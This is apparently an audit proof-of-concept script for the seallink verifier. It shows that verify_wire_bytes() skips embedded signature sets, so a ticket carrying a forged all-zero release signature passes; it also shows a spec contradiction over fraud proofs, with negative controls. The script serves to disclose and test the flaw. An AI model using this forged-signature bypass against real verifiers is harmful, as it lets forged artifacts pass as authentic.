#!/usr/bin/env python3
"""
PoC for H-S1-06 (Class I — Confirmed Spec + Implementation Exploit, HIGH):
SPEC-01 §7 Step 9b.4 Top-Level vs Recursive Embedded SignatureSet Verification Ambiguity
Breaks Mode 2c/3 seallink-log-fraud/1 Proofs (or Leaves Embedded seallink-ticket/1
Signatures Unchecked at Wire Ingress).

Demonstrates against unmodified tools/seallink_verifier.py with strict Draft 2020-12
JSON Schema validation ENABLED:
  1. Class I Wire-Ingress Bypass: Tier1Verifier.verify_wire_bytes() checks ONLY top-level
     `"signatures"` / `"guardian_approvals"` (seallink_verifier.py:2370), NEVER embedded
     SignatureSets inside bare objects. Consequently, a schema-valid `seallink-ticket/1`
     whose embedded `release.signatures.sigs[0].sig` is cryptographically FORGED (`"00"*64`)
     PASSES verify_wire_bytes()!
  2. Direct Spec Contradiction on Mode 2c/3 `seallink-log-fraud/1`: A schema-valid
     Mode 3 `seallink-log-fraud/1` (`fraud_mode="unauthorized_denial_mutation"`) carrying a
     structured `rec_b` (`seallink-log-revocation/1`) with a FORGED signature (`"00"*64`,
     the exact evidence that proves an unauthorized SMT mutation) ALSO PASSES
     verify_wire_bytes() ONLY because tools/seallink_verifier.py skips embedded SignatureSets!
     A clean-room Go/Rust verifier obeying SPEC-01 §7 Step 9b.4 literally ("verify every
     embedded SignatureSet... cryptographic signature validity") MUST refuse this lawful
     Mode 2c/3 fraud proof with WIRE_SIGNATURE!
  3. Negative controls:
     - Standalone `release` with forged signature refuses WIRE_SIGNATURE;
     - Tampered curve point in embedded `release.signatures.sigs[0].pk` DOES refuse WIRE_KEY
       at Step 9b.3 (proving Step 9b.3 IS recursive while Step 9b.4 is top-level-only!);
     - Literal recursive Step 9b.4 check refuses the forged `seallink-ticket/1` AND falsely
       refuses the lawful Mode 3 `seallink-log-fraud/1` proof.
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def _literal_recursive_step9b4(obj: Any) -> tuple[bool, str | None]:
    """Literal clean-room implementation of SPEC-01 §7 Step 9b.4 verifying EVERY embedded SignatureSet."""
    if isinstance(obj, list):
        for item in obj:
            ok, code = _literal_recursive_step9b4(item)
            if not ok:
                return False, code
        return True, None
    if isinstance(obj, dict):
        if "payload" in obj and ("signatures" in obj or "guardian_approvals" in obj):
            ok, code = sl.verify_envelope_signatures(obj)
            if not ok:
                return False, code
        for v in obj.values():
            ok, code = _literal_recursive_step9b4(v)
            if not ok:
                return False, code
    return True, None


def main() -> None:
    assert sv.jsonschema_available(), "strict Draft 2020-12 jsonschema must be available"
    v_all = sv.Tier1Verifier(
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )

    rel_sk = sl.deterministic_privkey("h-s1-06-rel-role")
    rel_op_sk = sl.deterministic_privkey("h-s1-06-rel-owner")
    art_id = {"digest": "aa" * 32, "scheme": "sha256"}
    t_sha = sl.artifact_target_id(art_id)
    issuer_pin = {
        "name": "id/rel",
        "owner_policy": {"kind": "key", "pk": sl.compressed_pubkey(rel_op_sk)},
        "registration": {"txid": "11" * 32, "vout": 0},
        "role_policy": {"m": 1, "pks": [sl.xonly_pubkey(rel_sk)]},
    }

    rel_payload = {
        "artifact_identity": art_id,
        "genesis": v_all.pinned_genesis,
        "issuer": issuer_pin,
        "lifecycle": "eternal",
        "network": "main",
        "product_id": "app/demo",
        "release_seq": 1,
        "released_at": 1770000000,
        "target_sha256": t_sha,
        "type": "seallink-release/1",
        "version_str": "1.0.0",
    }
    rel_env = sl.sign_envelope(rel_payload, [rel_sk])
    assert v_all.verify_wire_bytes(sl.jcs_encode(rel_env))[0]

    # Forge embedded release signature (all zeros)
    rel_env_forged = copy.deepcopy(rel_env)
    rel_env_forged["signatures"]["sigs"][0]["sig"] = "00" * 64

    # 1. seallink-ticket/1 with FORGED release.signatures PASSES verify_wire_bytes()!
    ticket_forged = {
        "artifact_identity": art_id,
        "genesis": v_all.pinned_genesis,
        "network": "main",
        "notarizations": [],
        "release": rel_env_forged,
        "target_sha256": t_sha,
        "type": "seallink-ticket/1",
    }
    ok_t, _ = v_all.verify_wire_bytes(sl.jcs_encode(ticket_forged))
    assert ok_t, "expected reference verify_wire_bytes to accept forged embedded release signature in ArtifactTicket"

    # 2. Lawful Mode 3 seallink-log-fraud/1 with structured forged rec_b
    gen_op = {"txid": "22" * 32, "vout": 1}
    log_id = sl.compute_log_id("main", v_all.pinned_genesis, "release", "id/rel", issuer_pin["registration"], gen_op)
    denial_key = f"rel:{t_sha}|*"
    rec_b_payload = {
        "denial_key": denial_key,
        "genesis": v_all.pinned_genesis,
        "issued_at": 1770000100,
        "issuer": issuer_pin,
        "log_id": log_id,
        "network": "main",
        "reason_code": "compromised",
        "role": "release",
        "state_seq": 1,
        "type": "seallink-log-revocation/1",
    }
    rec_b_forged = sl.sign_envelope(rec_b_payload, [rel_sk])
    rec_b_forged["signatures"]["sigs"][0]["sig"] = "00" * 64  # forged unauthorized revocation committed in SMT!
    rec_b_ca = sl.content_addr(rec_b_forged)
    smt_proof_b = sl.smt_prove({denial_key: rec_b_ca}, denial_key)
    cp_b_payload = {
        "batch_count": 0,
        "batch_root": "00" * 32,
        "checkpoints_root": "33" * 32,
        "cumulative_entries_count": 0,
        "denials_root": smt_proof_b["root"],
        "genesis": v_all.pinned_genesis,
        "genesis_seal_outpoint": gen_op,
        "issuer": issuer_pin,
        "log_id": log_id,
        "network": "main",
        "prev_log_outpoint": gen_op,
        "role": "release",
        "seq": 1,
        "terminal": True,
        "type": "seallink-log-checkpoint/1",
    }
    cp_b_env = sl.sign_envelope(cp_b_payload, [rel_sk])
    fraud_obj = {
        "cp_b": cp_b_env,
        "cp_b_txid": "44" * 32,
        "fraud_mode": "illegal_reversion",
        "genesis": v_all.pinned_genesis,
        "genesis_seal_outpoint": gen_op,
        "log_id": log_id,
        "network": "main",
        "rec_b": rec_b_forged,
        "role": "release",
        "smt_proof_b": smt_proof_b,
        "type": "seallink-log-fraud/1",
    }
    # Reference verifier accepts fraud_obj ONLY because verify_wire_bytes skips embedded SignatureSets!
    ok_f, res_f = v_all.verify_wire_bytes(sl.jcs_encode(fraud_obj))
    assert ok_f, f"expected reference verify_wire_bytes to accept Mode 3 fraud_obj, got {res_f}"

    # Literal clean-room Step 9b.4 recursive verifier REJECTS BOTH the forged ticket AND the lawful Mode 3 fraud proof!
    assert _literal_recursive_step9b4(ticket_forged) == (False, "WIRE_SIGNATURE")
    assert _literal_recursive_step9b4(fraud_obj) == (False, "WIRE_SIGNATURE")

    # === NEGATIVE CONTROLS ===
    # NC1: Standalone forged release refuses WIRE_SIGNATURE
    assert v_all.verify_wire_bytes(sl.jcs_encode(rel_env_forged)) == (False, "WIRE_SIGNATURE")
    # NC2: Embedded off-curve key in ArtifactTicket IS caught recursively at Step 9b.3 (WIRE_KEY)
    ticket_bad_key = copy.deepcopy(ticket_forged)
    ticket_bad_key["release"]["signatures"]["sigs"][0]["pk"] = "ff" * 32
    assert v_all.verify_wire_bytes(sl.jcs_encode(ticket_bad_key)) == (False, "WIRE_KEY")

    print("PASS H-S1-06: ArtifactTicket forged embedded sig wire bypass, Mode 3 LogFraud literal-Step-9b.4 contradiction, and negative controls verified.")


if __name__ == "__main__":
    main()
